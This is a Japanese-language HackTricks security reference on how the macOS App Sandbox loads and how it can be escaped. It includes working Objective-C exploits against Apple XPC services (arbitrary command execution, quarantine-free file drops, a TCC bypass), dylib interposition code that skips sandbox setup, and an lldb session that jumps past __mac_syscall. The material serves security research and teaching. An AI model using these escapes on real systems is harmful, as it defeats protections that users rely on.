# <span class="translation-source-anchor" id="macos-sandbox-debug--bypass"></span>macOSサンドボックスのデバッグと回避

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sandbox-loading-process"></span>サンドボックスの読み込みプロセス

<figure><img src="../../../../../images/image (901).png" alt=""><figcaption><p>画像提供：<a href="http://newosxbook.com/files/HITSB.pdf">http://newosxbook.com/files/HITSB.pdf</a></p></figcaption></figure>

前の画像では、エンタイトルメント **`com.apple.security.app-sandbox`** を持つアプリケーションを実行したときに、**サンドボックスがどのように読み込まれるか**を確認できます。

コンパイラはバイナリに `/usr/lib/libSystem.B.dylib` をリンクします。

次に、**`libSystem.B`** がいくつかの関数を呼び出し、最終的に **`xpc_pipe_routine`** がアプリケーションのエンタイトルメントを **`securityd`** に送信します。Securityd はプロセスをサンドボックス内に隔離すべきかどうかを確認し、必要であれば隔離します。\
最後に、**`__sandbox_ms`** を呼び出してサンドボックスを有効化します。この関数は **`__mac_syscall`** を呼び出します。<sup>[[1]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="possible-bypasses"></span>回避方法

### <span class="translation-source-anchor" id="bypassing-quarantine-attribute"></span>隔離属性の回避

サンドボックス化されたプロセスが作成した**ファイルには**、サンドボックスからの脱出を防ぐために**隔離属性**が付加されます。新しいアプリケーションをドロップして起動しようとしても、隔離フラグによって阻止されます。したがって、**隔離属性*なし*でファイルやフォルダをドロップできれば、App Sandboxから脱出できます**。`.app`バンドルをドロップして`open`で起動すればよいのです。新たに起動したプロセスは、あなたのサンドボックス内ではなくLaunchServicesの下で実行されるためです。

**隔離されていない状態でファイルをドロップ**する確実な方法は、**別のプロセスにファイルを作成させる**ことです。Mickey Jinの[**A New Era of macOS Sandbox Escapes**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)で説明されているように、**App Sandbox**はドロップされたファイルに隔離属性を付加しますが、**Service Sandboxで実行されるXPCサービスは付加しません**。そのため、認証不要のいくつかのXPCサービスを「隔離のロンダリング」の手段として利用できます。<sup>[[4]](#references)</sup>

- **CVE-2023-27944**（`TrialArchivingService`）および**CVE-2023-32414**（`ArchiveService`）：サンドボックス化されたアプリから渡されたアーカイブを指定した場所に展開し、展開された内容に**隔離の拡張属性を引き継ぎません**。
- **CVE-2023-42977**（`PerfPowerServicesSignpostReader`）：`submitSignpostDataWithConfig:`のパストラバーサルにより、**隔離属性なしで任意のディレクトリを作成**できました。これだけで、コンテナの外部に`.app`バンドルの構造全体を構築できます。
- **CVE-2024-27864**（`diskimagescontroller.xpc`）：隔離属性の付いたDMGをアタッチしても、**その結果作成されるデバイスは隔離されない**ため、マウントしたボリューム上のアプリを起動できます。

> [!TIP]
> 展開すると通常、**実行権限ビットが失われます**。CVE-2023-27944で使われた回避策は、既存の署名済みシステムバイナリ（例：`/System/Library/CoreServices/Automator Application Stub`）への**シンボリックリンク**をバンドルのメイン実行ファイルとして配置することでした。これにより、ドロップしたファイルに`+x`を付けなくても起動できます。

> [!CAUTION]
> これが機能するのは、チェックが**起動対象の項目に付けられたフラグ**に基づいて行われるためです。*「FinderまたはGUIからアプリやその他の実行可能コードを実行すると、macOSは読み込み前にその隔離フラグを確認します」*、その後で初めて *「完全な『初回実行』セキュリティチェックのためにGatekeeperへ引き渡されます」*（[解説：隔離](https://eclecticlight.co/2021/12/11/explainer-quarantine/)）。起動するバンドルにフラグがなければ、Gatekeeperによる確認もありません。まさにこれが、上記のCVEが提供する手段です。<sup>[[5]](#references)</sup>
>
> `.app`バンドルがすでに実行を許可されている（隔離属性があり、「実行を許可」のフラグが設定されている）場合、それを悪用することもできます。ただし、特権TCC権限がない限り **`.app`** バンドル内には書き込めません（サンドボックス内ではその権限はありません）。

### <span class="translation-source-anchor" id="abusing-open-functionality"></span>open機能の悪用

[**Wordのサンドボックス回避に関する最後の例**](macos-office-sandbox-bypasses.md#word-sandbox-bypass-via-login-items-and-.zshenv)では、**`open`** CLI機能を悪用してサンドボックスを回避できることが分かります。


{{#ref}}
macos-office-sandbox-bypasses.md
{{#endref}}

### <span class="translation-source-anchor" id="launch-agentsdaemons"></span>Launch Agent／Daemon

アプリケーションがサンドボックス化されることを**意図している**場合（`com.apple.security.app-sandbox`）でも、たとえばLaunchAgent（`~/Library/LaunchAgents`）から**実行される**場合は、サンドボックスを回避できます。\
[**この記事**](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)で説明されているように、サンドボックス化されたアプリケーションで永続化を実現したい場合、LaunchAgentとして自動実行されるように設定し、DyLib環境変数を介して悪意のあるコードを注入することも可能です。<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-auto-start-locations"></span>自動起動場所の悪用

サンドボックス化されたプロセスが、**後にサンドボックス化されていないアプリケーションがバイナリを実行する**場所に**書き込み**できる場合、そこにバイナリを置くだけで**サンドボックスから脱出**できます。この種の場所の好例は、`~/Library/LaunchAgents`や`/System/Library/LaunchDaemons`です。

この場合、**2段階**が必要になることもあります。**より許容範囲の広いサンドボックス**（`file-read*`、`file-write*`）を持つプロセスにコードを実行させ、そのコードが**サンドボックス化されずに実行される**場所に実際に書き込むようにします。

**自動起動場所**については、このページを確認してください：


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

### <span class="translation-source-anchor" id="abusing-other-processes"></span>他のプロセスの悪用

サンドボックス化されたプロセスから、制限の緩いサンドボックス（またはサンドボックスなし）で実行中の**他のプロセスを侵害**できれば、それらのサンドボックスへ脱出できます：


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

### <span class="translation-source-anchor" id="available-system-and-user-mach-services"></span>利用可能なシステムおよびユーザーのMachサービス

サンドボックスでは、プロファイル`application.sb`で定義されているXPCを介して、特定の**Machサービス**との通信も許可されています。これらのサービスのいずれかを**悪用**できれば、**サンドボックスから脱出**できる可能性があります。

[この解説](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)に示されているように、Machサービスに関する情報は`/System/Library/xpc/launchd.plist`に保存されています。このファイル内で`<string>System</string>`および`<string>User</string>`を検索すると、システムとユーザーのすべてのMachサービスを見つけることができます。<sup>[[4]](#references)</sup>

さらに、`bootstrap_look_up`を呼び出すことで、Machサービスがサンドボックス化されたアプリケーションから利用可能かどうかを確認できます：

```objectivec
void checkService(const char *serviceName) {
    mach_port_t service_port = MACH_PORT_NULL;
    kern_return_t err = bootstrap_look_up(bootstrap_port, serviceName, &service_port);
    if (!err) {
      NSLog(@"available service:%s", serviceName);
      mach_port_deallocate(mach_task_self_, service_port);
    }
}

void print_available_xpc(void) {
    NSDictionary<NSString*, id>* dict = [NSDictionary dictionaryWithContentsOfFile:@"/System/Library/xpc/launchd.plist"];
    NSDictionary<NSString*, id>* launchDaemons = dict[@"LaunchDaemons"];
    for (NSString* key in launchDaemons) {
      NSDictionary<NSString*, id>* job = launchDaemons[key];
      NSDictionary<NSString*, id>* machServices = job[@"MachServices"];
      for (NSString* serviceName in machServices) {
          checkService(serviceName.UTF8String);
      }
    }
}
```

### <span class="translation-source-anchor" id="available-pid-mach-services"></span>利用可能なPID Machサービス

これらのMachサービスは、最初に[この解説でサンドボックスから脱出する](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)ために悪用されました。当時、アプリケーションとそのフレームワークが必要とする**すべてのXPCサービス**は、アプリのPIDドメイン内で参照できました（これらは`ServiceType`が`Application`であるMachサービスです）。<sup>[[4]](#references)</sup>

**PIDドメインのXPCサービスに接続する**には、次のような行をアプリ内に登録するだけで済みます：

```objectivec
[[NSBundle bundleWithPath:@“/System/Library/PrivateFrameworks/ShoveService.framework"]load];
```

さらに、`System/Library/xpc/launchd.plist`内で`<string>Application</string>`を検索すると、すべての**Application** Machサービスを見つけることができます。

有効なXPCサービスを見つけるもう1つの方法は、次の場所にあるものを確認することです：

```bash
find /System/Library/Frameworks -name "*.xpc"
find /System/Library/PrivateFrameworks -name "*.xpc"
```

この手法を悪用した例は[**元の解説**](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)に複数ありますが、以下にその概要を示します。<sup>[[4]](#references)</sup>

#### /System/Library/PrivateFrameworks/StorageKit.framework/XPCServices/storagekitfsrunner.xpc

このサービスは常に`YES`を返すことで、すべてのXPC接続を許可し、`runTask:arguments:withReply:`メソッドは任意のパラメーターで任意のコマンドを実行します。

エクスプロイトは「とても単純で」:

```objectivec
@protocol SKRemoteTaskRunnerProtocol
-(void)runTask:(NSURL *)task arguments:(NSArray *)args withReply:(void (^)(NSNumber *, NSError *))reply;
@end

void exploit_storagekitfsrunner(void) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/StorageKit.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.storagekitfsrunner"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(SKRemoteTaskRunnerProtocol)];
    [conn setInterruptionHandler:^{NSLog(@"connection interrupted!");}];
    [conn setInvalidationHandler:^{NSLog(@"connection invalidated!");}];
    [conn resume];
    
    [[conn remoteObjectProxy] runTask:[NSURL fileURLWithPath:@"/usr/bin/touch"] arguments:@[@"/tmp/sbx"] withReply:^(NSNumber *bSucc, NSError *error) {
        NSLog(@"run task result:%@, error:%@", bSucc, error);
    }];
}
```

#### /System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework/XPCServices/AudioAnalyticsHelperService.xpc

このXPCサービスは常に`YES`を返してすべてのクライアントを許可し、`createZipAtPath:hourThreshold:withReply:`メソッドはフォルダーのパスを受け取り、それをZIPファイルに圧縮しました。

そのため、偽のアプリフォルダー構造を作成して圧縮し、それを解凍して実行すれば、サンドボックスから脱出できます。新しいファイルには検疫属性が付与されないためです。

エクスプロイトは次のとおりです:

```objectivec
@protocol AudioAnalyticsHelperServiceProtocol
-(void)pruneZips:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
-(void)createZipAtPath:(NSString *)path hourThreshold:(int)threshold withReply:(void (^)(id *))reply;
@end
void exploit_AudioAnalyticsHelperService(void) {
    NSString *currentPath = NSTemporaryDirectory();
    chdir([currentPath UTF8String]);
    NSLog(@"======== preparing payload at the current path:%@", currentPath);
    system("mkdir -p compressed/poc.app/Contents/MacOS; touch 1.json");
    [@"#!/bin/bash\ntouch /tmp/sbx\n" writeToFile:@"compressed/poc.app/Contents/MacOS/poc" atomically:YES encoding:NSUTF8StringEncoding error:0];
    system("chmod +x compressed/poc.app/Contents/MacOS/poc");
    
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/AudioAnalyticsInternal.framework"] load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.internal.audioanalytics.helper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(AudioAnalyticsHelperServiceProtocol)];
    [conn resume];
    
    [[conn remoteObjectProxy] createZipAtPath:currentPath hourThreshold:0 withReply:^(id *error){
        NSDirectoryEnumerator *dirEnum = [[[NSFileManager alloc] init] enumeratorAtPath:currentPath];
        NSString *file;
        while ((file = [dirEnum nextObject])) {
            if ([[file pathExtension] isEqualToString: @"zip"]) {
                // open the zip
                NSString *cmd = [@"open " stringByAppendingString:file];
                system([cmd UTF8String]);

                sleep(3); // wait for decompression and then open the payload (poc.app)
                NSString *cmd2 = [NSString stringWithFormat:@"open /Users/%@/Downloads/%@/poc.app", NSUserName(), [file stringByDeletingPathExtension]];
                system([cmd2 UTF8String]);
                break;
            }
        }
    }];
}
```

#### /System/Library/PrivateFrameworks/WorkflowKit.framework/XPCServices/ShortcutsFileAccessHelper.xpc

このXPCサービスは、任意の接続を受け入れる`extendAccessToURL:completion:`メソッドを介して、任意のURLへの読み書きアクセスをXPCクライアントに許可します。XPCサービスはFDAを持つため、これらの権限を悪用してTCCを完全に回避できます。

エクスプロイトは次のとおりです:

```objectivec
@protocol WFFileAccessHelperProtocol
- (void) extendAccessToURL:(NSURL *) url completion:(void (^) (FPSandboxingURLWrapper *, NSError *))arg2;
@end
typedef int (*PFN)(const char *);
void expoit_ShortcutsFileAccessHelper(NSString *target) {
    [[NSBundle bundleWithPath:@"/System/Library/PrivateFrameworks/WorkflowKit.framework"]load];
    NSXPCConnection * conn = [[NSXPCConnection alloc] initWithServiceName:@"com.apple.WorkflowKit.ShortcutsFileAccessHelper"];
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(WFFileAccessHelperProtocol)];
    [conn.remoteObjectInterface setClasses:[NSSet setWithArray:@[[NSError class], objc_getClass("FPSandboxingURLWrapper")]] forSelector:@selector(extendAccessToURL:completion:) argumentIndex:0 ofReply:1];
    [conn resume];
    
    [[conn remoteObjectProxy] extendAccessToURL:[NSURL fileURLWithPath:target] completion:^(FPSandboxingURLWrapper *fpWrapper, NSError *error) {
        NSString *sbxToken = [[NSString alloc] initWithData:[fpWrapper scope] encoding:NSUTF8StringEncoding];
        NSURL *targetURL = [fpWrapper url];
        
        void *h = dlopen("/usr/lib/system/libsystem_sandbox.dylib", 2);
        PFN sandbox_extension_consume = (PFN)dlsym(h, "sandbox_extension_consume");
        if (sandbox_extension_consume([sbxToken UTF8String]) == -1)
            NSLog(@"Fail to consume the sandbox token:%@", sbxToken);
        else {
            NSLog(@"Got the file R&W permission with sandbox token:%@", sbxToken);
            NSLog(@"Read the target content:%@", [NSData dataWithContentsOfURL:targetURL]);
        }
    }];
}
```

### <span class="translation-source-anchor" id="static-compiling--dynamically-linking"></span>静的コンパイルと動的リンク

[**この調査**](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)では、サンドボックスを回避する2つの方法が発見されました。サンドボックスは**libSystem**ライブラリの読み込み時にユーザーランドで適用されるため、バイナリがこれを読み込まずに済めば、サンドボックスは適用されません:<sup>[[2]](#references)</sup>

- バイナリを**完全に静的コンパイル**すれば、そのライブラリの読み込みを回避できます。
- **バイナリがライブラリを一切読み込む必要がなければ**（リンカーもlibSystem内にあるため）、libSystemを読み込む必要はありません。

### <span class="translation-source-anchor" id="shellcodes"></span>シェルコード

**シェルコードでさえ**、ARM64では`libSystem.dylib`にリンクする必要がある点に注意してください:

```bash
ld -o shell shell.o -macosx_version_min 13.0
ld: dynamic executables or dylibs must link with libSystem.dylib for architecture arm64
```

### <span class="translation-source-anchor" id="not-inherited-restrictions"></span>継承されない制限

**[この解説の補足](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)** で説明したように、次のようなサンドボックス制限は:<sup>[[4]](#references)</sup>

```
(version 1)
(allow default)
(deny file-write* (literal "/private/tmp/sbx"))
```

たとえば、次を実行する新しいプロセスによって回避できます:

```bash
mkdir -p /tmp/poc.app/Contents/MacOS
echo '#!/bin/sh\n touch /tmp/sbx' > /tmp/poc.app/Contents/MacOS/poc
chmod +x /tmp/poc.app/Contents/MacOS/poc
open /tmp/poc.app
```

ただし当然ながら、この新しいプロセスは親プロセスのエンタイトルメントや権限を継承しません。

### <span class="translation-source-anchor" id="replacing-an-inherited-sandbox-with-spawn-attributes-older-macos"></span>spawn属性による継承済みサンドボックスの置き換え（旧macOS）

通常の`posix_spawn()`の子プロセスは、親のサンドボックスを継承します。2026年2月の修正より前のmacOSビルドでは、サンドボックス化された親プロセスが、`posix_spawnattr_setmacpolicyinfo_np()`を介して`Sandbox` MACポリシーに**組み込みプロファイル名**を渡すことができました。すると子プロセスには、親の制限*ではなく*そのプロファイルが適用されました。組み込みの`no-network`プロファイルでもユーザーのホームディレクトリへのアクセスは許可されていたため、`/bin/bash`などの子プロセスは、App Sandboxの親プロセスには操作できないファイルを操作できました。これは、別のサービスがプロセスを起動する[LaunchServicesの`open`経由の方法](#not-inherited-restrictions)とは異なります。一般的な入力経路については、[MACFポリシー固有のspawn属性](../../macos-macf-mandatory-access-control-framework.md#policy-specific-spawn-attributes-as-a-macf-input)を参照してください。<sup>[[7]](#references)</sup>

境界をテストするには、**影響を受けた隔離済みの macOS ホスト**上で、アプリコンテナの外にあるホームディレクトリに無害なカナリアファイルを作成します。すでにサンドボックス化された親プロセスから同じ子プロセスを起動し、まず通常の `posix_spawn()` を使い、次に `no-network` を選択する Sandbox spawn-attribute blob を使います。そのうえで、子プロセスがカナリアファイルを読み取れるかどうかを比較します。以下のコード片では、Siguza の[サンプルランチャー](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)にある非公開の `sandbox_spawnattr_t` 定義と関数宣言を使用しています。テストアプリに組み込む際は、通常のエラー処理を追加してください。<sup>[[7]](#references)[[8]](#references)</sup>

```c
sandbox_spawnattr_t sb;
posix_spawnattr_t attr;
pid_t pid;
char *argv[] = {"/bin/bash", "-c", "cat \"$HOME/sandbox-canary.txt\"", NULL};
sandbox_spawnattrs_init(&sb);
sandbox_spawnattrs_setprofilename(&sb, "no-network");
posix_spawnattr_init(&attr);
posix_spawnattr_setmacpolicyinfo_np(&attr, "Sandbox", &sb, sizeof(sb));
int err = posix_spawn(&pid, "/bin/bash", NULL, &attr, argv, environ);
if (!err) waitpid(pid, NULL, 0);
```

`posix_spawn()` が正常に戻ったからといって、脱出が成功した証拠にはなりません。通常の子プロセスを基準として、**子プロセスの実効的なファイルアクセス**を確認してください。パッチ適用済みのシステムでは、非公開の `com.apple.private.security.sandbox-spawnattrs` エンタイトルメントを持たない限り、すでにサンドボックス化された呼び出し元が要求する組み込みプロファイルは拒否されます。この過去の挙動を、現在も使えるバイパスとして扱わないでください。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="entitlements"></span>エンタイトルメント

アプリケーションが特定の**エンタイトルメント**を持っている場合、次の例のように、一部の**操作**は**サンドボックスで許可される**ことがある点に注意してください。

```scheme
(when (entitlement "com.apple.security.network.client")
      (allow network-outbound (remote ip))
      (allow mach-lookup
             (global-name "com.apple.airportd")
             (global-name "com.apple.cfnetwork.AuthBrokerAgent")
             (global-name "com.apple.cfnetwork.cfnetworkagent")
             [...]
```

### <span class="translation-source-anchor" id="interposting-bypass"></span>Interposting によるバイパス

**Interposting**の詳細については、以下を参照してください。


{{#ref}}
../../../macos-proces-abuse/macos-function-hooking.md
{{#endref}}

#### <span class="translation-source-anchor" id="interpost-_libsecinit_initializer-to-prevent-the-sandbox"></span>`_libsecinit_initializer`をインターポーズしてサンドボックスを回避する

```c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>

void _libsecinit_initializer(void);

void overriden__libsecinit_initializer(void) {
    printf("_libsecinit_initializer called\n");
}

__attribute__((used, section("__DATA,__interpose"))) static struct {
	void (*overriden__libsecinit_initializer)(void);
	void (*_libsecinit_initializer)(void);
}
_libsecinit_initializer_interpose = {overriden__libsecinit_initializer, _libsecinit_initializer};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand
_libsecinit_initializer called
Sandbox Bypassed!
```

#### <span class="translation-source-anchor" id="interpost-__mac_syscall-to-prevent-the-sandbox"></span>`__mac_syscall`をインターポーズしてサンドボックスを回避する

```c:interpose.c
// gcc -dynamiclib interpose.c -o interpose.dylib

#include <stdio.h>
#include <string.h>

// Forward Declaration
int __mac_syscall(const char *_policyname, int _call, void *_arg);

// Replacement function
int my_mac_syscall(const char *_policyname, int _call, void *_arg) {
    printf("__mac_syscall invoked. Policy: %s, Call: %d\n", _policyname, _call);
    if (strcmp(_policyname, "Sandbox") == 0 && _call == 0) {
        printf("Bypassing Sandbox initiation.\n");
        return 0; // pretend we did the job without actually calling __mac_syscall
    }
    // Call the original function for other cases
    return __mac_syscall(_policyname, _call, _arg);
}

// Interpose Definition
struct interpose_sym {
    const void *replacement;
    const void *original;
};

// Interpose __mac_syscall with my_mac_syscall
__attribute__((used)) static const struct interpose_sym interposers[] __attribute__((section("__DATA, __interpose"))) = {
    { (const void *)my_mac_syscall, (const void *)__mac_syscall },
};
```

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./sand

__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 2
__mac_syscall invoked. Policy: Sandbox, Call: 0
Bypassing Sandbox initiation.
__mac_syscall invoked. Policy: Quarantine, Call: 87
__mac_syscall invoked. Policy: Sandbox, Call: 4
Sandbox Bypassed!
```

### <span class="translation-source-anchor" id="debug--bypass-sandbox-with-lldb"></span>lldb を使ったサンドボックスのデバッグとバイパス

サンドボックス化されるはずのアプリケーションをコンパイルしてみましょう。

{{#tabs}}
{{#tab name="sand.c"}}

```c
#include <stdlib.h>
int main() {
    system("cat ~/Desktop/del.txt");
}
```

{{#endtab}}

{{#tab name="entitlements.xml"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
<key>com.apple.security.app-sandbox</key>
<true/>
</dict>
</plist>
```

{{#endtab}}

{{#tab name="Info.plist"}}

```xml
<plist version="1.0">
<dict>
    <key>CFBundleIdentifier</key>
    <string>xyz.hacktricks.sandbox</string>
    <key>CFBundleName</key>
    <string>Sandbox</string>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

次に、アプリをコンパイルします。

```bash
# Compile it
gcc -Xlinker -sectcreate -Xlinker __TEXT -Xlinker __info_plist -Xlinker Info.plist sand.c -o sand

# Create a certificate for "Code Signing"

# Apply the entitlements via signing
codesign -s <cert-name> --entitlements entitlements.xml sand
```

> [!CAUTION]
> アプリは、**`~/Desktop/del.txt`** ファイルの**読み取り**を試みますが、**サンドボックスによって許可されません**。\
> サンドボックスをバイパスすると読み取れるようになるため、そこにファイルを作成します。
>
> ```bash
> echo "Sandbox Bypassed" > ~/Desktop/del.txt
> ```

サンドボックスがいつ読み込まれるかを確認するため、アプリケーションをデバッグしてみましょう。

```bash
# Load app in debugging
lldb ./sand

# Set breakpoint in xpc_pipe_routine
(lldb) b xpc_pipe_routine

# run
(lldb) r

# This breakpoint is reached by different functionalities
# Check in the backtrace is it was de sandbox one the one that reached it
# We are looking for the one libsecinit from libSystem.B, like the following one:
(lldb) bt
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x00000001873d4178 libxpc.dylib`xpc_pipe_routine
    frame #1: 0x000000019300cf80 libsystem_secinit.dylib`_libsecinit_appsandbox + 584
    frame #2: 0x00000001874199c4 libsystem_trace.dylib`_os_activity_initiate_impl + 64
    frame #3: 0x000000019300cce4 libsystem_secinit.dylib`_libsecinit_initializer + 80
    frame #4: 0x0000000193023694 libSystem.B.dylib`libSystem_initializer + 272

# To avoid lldb cutting info
(lldb) settings set target.max-string-summary-length 10000

# The message is in the 2 arg of the xpc_pipe_routine function, get it with:
(lldb) p (char *) xpc_copy_description($x1)
(char *) $0 = 0x000000010100a400 "<dictionary: 0x6000026001e0> { count = 5, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REGISTRATION_MESSAGE_SHORT_NAME_KEY\" => <string: 0x600000c00d80> { length = 4, contents = \"sand\" }\n\t\"SECINITD_REGISTRATION_MESSAGE_IMAGE_PATHS_ARRAY_KEY\" => <array: 0x600000c00120> { count = 42, capacity = 64, contents =\n\t\t0: <string: 0x600000c000c0> { length = 14, contents = \"/tmp/lala/sand\" }\n\t\t1: <string: 0x600000c001e0> { length = 22, contents = \"/private/tmp/lala/sand\" }\n\t\t2: <string: 0x600000c000f0> { length = 26, contents = \"/usr/lib/libSystem.B.dylib\" }\n\t\t3: <string: 0x600000c00180> { length = 30, contents = \"/usr/lib/system/libcache.dylib\" }\n\t\t4: <string: 0x600000c00060> { length = 37, contents = \"/usr/lib/system/libcommonCrypto.dylib\" }\n\t\t5: <string: 0x600000c001b0> { length = 36, contents = \"/usr/lib/system/libcompiler_rt.dylib\" }\n\t\t6: <string: 0x600000c00330> { length = 33, contents = \"/usr/lib/system/libcopyfile.dylib\" }\n\t\t7: <string: 0x600000c00210> { length = 35, contents = \"/usr/lib/system/libcorecry"...

# The 3 arg is the address were the XPC response will be stored
(lldb) register read x2
  x2 = 0x000000016fdfd660

# Move until the end of the function
(lldb) finish

# Read the response
## Check the address of the sandbox container in SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY
(lldb) memory read -f p 0x000000016fdfd660 -c 1
0x16fdfd660: 0x0000600003d04000
(lldb) p (char *) xpc_copy_description(0x0000600003d04000)
(char *) $4 = 0x0000000100204280 "<dictionary: 0x600003d04000> { count = 7, transaction: 0, voucher = 0x0, contents =\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ID_KEY\" => <string: 0x600000c04d50> { length = 22, contents = \"xyz.hacktricks.sandbox\" }\n\t\"SECINITD_REPLY_MESSAGE_QTN_PROC_FLAGS_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_MESSAGE_CONTAINER_ROOT_PATH_KEY\" => <string: 0x600000c04e10> { length = 65, contents = \"/Users/carlospolop/Library/Containers/xyz.hacktricks.sandbox/Data\" }\n\t\"SECINITD_REPLY_MESSAGE_SANDBOX_PROFILE_DATA_KEY\" => <data: 0x600001704100>: { length = 19027 bytes, contents = 0x0000f000ba0100000000070000001e00350167034d03c203... }\n\t\"SECINITD_REPLY_MESSAGE_VERSION_NUMBER_KEY\" => <int64: 0xaa3e660cef06712f>: 1\n\t\"SECINITD_MESSAGE_TYPE_KEY\" => <uint64: 0xaabe660cef067137>: 2\n\t\"SECINITD_REPLY_FAILURE_CODE\" => <uint64: 0xaabe660cef067127>: 0\n}"

# To bypass the sandbox we need to skip the call to __mac_syscall
# Lets put a breakpoint in __mac_syscall when x1 is 0 (this is the code to enable the sandbox)
(lldb) breakpoint set --name __mac_syscall --condition '($x1 == 0)'
(lldb) c

# The 1 arg is the name of the policy, in this case "Sandbox"
(lldb) memory read -f s $x0
0x19300eb22: "Sandbox"

#
# BYPASS
#

# Due to the previous bp, the process will be stopped in:
Process 2517 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000187659900 libsystem_kernel.dylib`__mac_syscall
libsystem_kernel.dylib`:
->  0x187659900 <+0>:  mov    x16, #0x17d
    0x187659904 <+4>:  svc    #0x80
    0x187659908 <+8>:  b.lo   0x187659928               ; <+40>
    0x18765990c <+12>: pacibsp

# To bypass jump to the b.lo address modifying some registers first
(lldb) breakpoint delete 1 # Remove bp
(lldb) register write $pc 0x187659928 #b.lo address
(lldb) register write $x0 0x00
(lldb) register write $x1 0x00
(lldb) register write $x16 0x17d
(lldb) c
Process 2517 resuming
Sandbox Bypassed!
Process 2517 exited with status = 0 (0x00000000)
```

> [!WARNING] > **サンドボックスをバイパスしても、TCC**はデスクトップからのファイル読み取りを許可するかどうか、ユーザーに確認します。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Jonathan Levin - Apple のサンドボックス：泥沼をさらに深く掘り下げる（HITB GSEC 2016 スライド）](http://newosxbook.com/files/HITSB.pdf)
- [2] [Saagar Jha - Mac App Store のサンドボックス脱出](https://saagarjha.com/blog/2020/05/20/mac-app-store-sandbox-escape/)
- [3] [Jonathan Levin - Apple のサンドボックス：泥沼をさらに深く掘り下げる（HITB GSEC 2016）](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Mickey Jin - macOS サンドボックス脱出の新時代](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)（隔離属性のないファイルを XPC サービス経由で配置：CVE-2023-27944、CVE-2023-32414、CVE-2023-42977、CVE-2024-27864）
- [5] [エクレクティック・ライト・カンパニー - 解説：隔離](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
- [6] [Vicarius vSociety - CVE-2023-26818（サンドボックス）：DyLibインジェクションを使ったTelegramによるmacOS TCCの回避（パート2）](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
- [7] [実行可能ファイルの起動によるAppleサンドボックスの回避](https://wts.dev/posts/sandbox-spawnattrs-escape/)
- [8] [Siguza - 組み込みプロファイル向けのsandbox-exec](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
